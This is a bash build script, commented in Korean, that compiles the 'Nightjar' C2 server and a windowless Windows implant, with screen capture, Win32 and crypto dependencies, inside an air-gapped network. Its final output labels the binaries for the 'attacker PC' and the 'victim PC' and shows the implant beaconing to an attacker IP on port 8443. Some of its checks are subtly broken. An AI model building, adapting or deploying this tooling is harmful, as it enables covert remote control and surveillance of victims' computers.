#!/usr/bin/env bash
# Nightjar 폐쇄망 안 빌드 (오프라인)
#
# offline-pkg/ 폴더가 현재 디렉토리에 있어야 한다.
# (fetch_offline.sh 로 준비한 것을 USB 로 가져온 것)
#
# 사용:
#   1. offline-pkg/ 를 폐쇄망 PC 에 풀기
#   2. cd offline-pkg
#   3. ./build/build_offline.sh
#
# 결과:
#   dist/nightjar-c2.exe    (C2 서버)
#   dist/nightjar.exe       (임플란트)

set -euo pipefail
cd "$(dirname "$0")/.."

# ── 0. 환경 확인 ─────────────────────────────────────────────────────
echo "=========================================="
echo "  Nightjar 오프라인 빌드"
echo "=========================================="

# Windows 확인
if [ "$(uname)" != "CYGWIN*" ] && [ "$(uname)" != "MSYS*" ] && [ "$(uname)" != "MINGW*" ]; then
    # Git Bash / WSL 에서도 동작
    :
fi

ARCH=$(uname -m)
case "$ARCH" in
    x86_64|amd64) ARCH="amd64" ;;
    aarch64|arm64) ARCH="arm64" ;;
    *) echo "[!] 아키텍처: $ARCH (amd64 또는 arm64 이어야 함)"; exit 1 ;;
esac
echo "  아키텍처: $ARCH"

# ── 1. Python 임베디드 설치 ──────────────────────────────────────────
echo ""
echo "[1/5] Python 임베디드 설치..."
if [ ! -d "python-embed" ]; then
    # zip 풀기
    if command -v unzip &>/dev/null; then
        unzip -q bin/python-embed.zip -d python-embed
    elif command -v jar &>/dev/null; then
        jar xf bin/python-embed.zip && mv * python-embed/ 2>/dev/null || true
    else
        # PowerShell 로 (Windows)
        echo "    [i] unzip 없음, PowerShell 로 풀기"
        # Windows 에서는 powershell -c "Expand-Archive ..."
        echo "    [!] unzip 이 필요합니다. Git Bash 에 포함됨."
        exit 1
    fi
fi

# python-embed.zip 은 site-packages 없이 minimal
# pip 를 추가해야 함 → get-pip.py 필요
# 하지만 오프라인이라 uv 로 직접 wheel 설치
PYTHON_EXE="python-embed/python.exe"
[ -f "$PYTHON_EXE" ] || PYTHON_EXE="python-embed/python3.exe"
[ -f "$PYTHON_EXE" ] || { echo "[!] python.exe 못 찾음"; exit 1; }
echo "    ✓ $PYTHON_EXE"

# python311.zip 수정: import site 활성화
# (임베디드 Python 은 기본적으로 site 패키지를 안 읽음)
for ZIPPY in python-embed/python3*.zip; do
    if [ -f "$ZIPPY" ]; then
        # "import site" 주석 해제
        # zip 파일 안의 python3xx._pth 를 수정
        # 간단히: _pth 파일 직접 생성
        PYVER=$(echo "$ZIPPY" | grep -oP 'python3\K\d+' || echo "11")
        cat > "python-embed/python3${PYVER}._pth" <<EOF
python3${PYVER}.zip
.
Lib/site-packages
import site
EOF
        echo "    ✓ python3${PYVER}._pth (import site 활성화)"
        break
    fi
done

# ── 2. uv 설치 ───────────────────────────────────────────────────────
echo ""
echo "[2/5] uv 설치..."
if [ ! -f "uv.exe" ] && [ ! -f "uv" ]; then
    if command -v unzip &>/dev/null; then
        unzip -q bin/uv.zip -d .
    else
        echo "    [!] unzip 이 필요합니다."
        exit 1
    fi
    # uv.exe 찾기
    if [ -f "uv.exe" ]; then
        echo "    ✓ uv.exe"
    elif [ -f "uv" ]; then
        echo "    ✓ uv"
    else
        # zip 안에 서브폴더 있을 수 있음
        UV_BIN=$(find . -maxdepth 2 -name "uv*.exe" -o -name "uv" -type f 2>/dev/null | head -1)
        if [ -n "$UV_BIN" ]; then
            cp "$UV_BIN" ./uv.exe 2>/dev/null || cp "$UV_BIN" ./uv
            echo "    ✓ uv ($(basename "$UV_BIN"))"
        else
            echo "[!] uv 바이너리 못 찾음"
            exit 1
        fi
    fi
fi
UV_CMD="./uv.exe"
[ -f "./uv" ] && [ ! -f "./uv.exe" ] && UV_CMD="./uv"
echo "    ✓ $UV_CMD $($UV_CMD --version 2>/dev/null || echo 'ok')"

# ── 3. 가상환경 + wheel 설치 ─────────────────────────────────────────
echo ""
echo "[3/5] 가상환경 생성 + wheel 설치 (오프라인)..."

# uv 로 venv 생성 (임베디드 Python 사용)
$UV_CMD venv .venv --python "$PYTHON_EXE" 2>&1 | tail -3

# wheel 설치 (오프라인: --offline)
$UV_CMD pip install \
    --python .venv/bin/python \
    --offline \
    --find-links wheels/ \
    flask \
    cryptography \
    mss \
    pillow \
    psutil \
    pyinstaller \
    2>&1 | tail -5

# pywin32 (Windows 전용)
$UV_CMD pip install \
    --python .venv/bin/python \
    --offline \
    --find-links wheels/ \
    pywin32 \
    2>&1 | tail -3

echo "    ✓ 의존성 설치 완료"

# ── 4. PyInstaller 빌드 ──────────────────────────────────────────────
echo ""
echo "[4/5] PyInstaller 빌드..."

# C2 서버
echo "    → nightjar-c2.exe"
.venv/bin/python -m PyInstaller \
    --onefile \
    --name nightjar-c2 \
    --distpath dist \
    --workpath build-work-c2 \
    --specpath build-work-c2 \
    --hidden-import cryptography \
    c2/server.py \
    2>&1 | tail -3

# 임플란트
echo "    → nightjar.exe"
.venv/bin/python -m PyInstaller \
    --onefile \
    --windowed \
    --name nightjar \
    --distpath dist \
    --workpath build-work-implant \
    --specpath build-work-implant \
    --hidden-import win32api \
    --hidden-import win32con \
    --hidden-import win32gui \
    --hidden-import pythoncom \
    --hidden-import mss \
    --hidden-import PIL \
    --hidden-import cryptography \
    implant/main.py \
    2>&1 | tail -3

# ── 5. 결과 확인 ─────────────────────────────────────────────────────
echo ""
echo "[5/5] 결과..."
if [ -f "dist/nightjar-c2.exe" ]; then
    echo "    ✓ dist/nightjar-c2.exe ($(du -h dist/nightjar-c2.exe | cut -f1))"
else
    echo "    [!] nightjar-c2.exe 없음"
fi
if [ -f "dist/nightjar.exe" ]; then
    echo "    ✓ dist/nightjar.exe ($(du -h dist/nightjar.exe | cut -f1))"
else
    echo "    [!] nightjar.exe 없음"
fi

echo ""
echo "=========================================="
echo "  빌드 완료"
echo "=========================================="
echo ""
echo "  dist/nightjar-c2.exe   → 공격자 PC"
echo "  dist/nightjar.exe      → 피해자 PC"
echo ""
echo "  사용:"
echo "    nightjar-c2.exe --port 8443 --no-tls"
echo "    nightjar.exe --c2-url http://<공격자IP>:8443"
echo "=========================================="
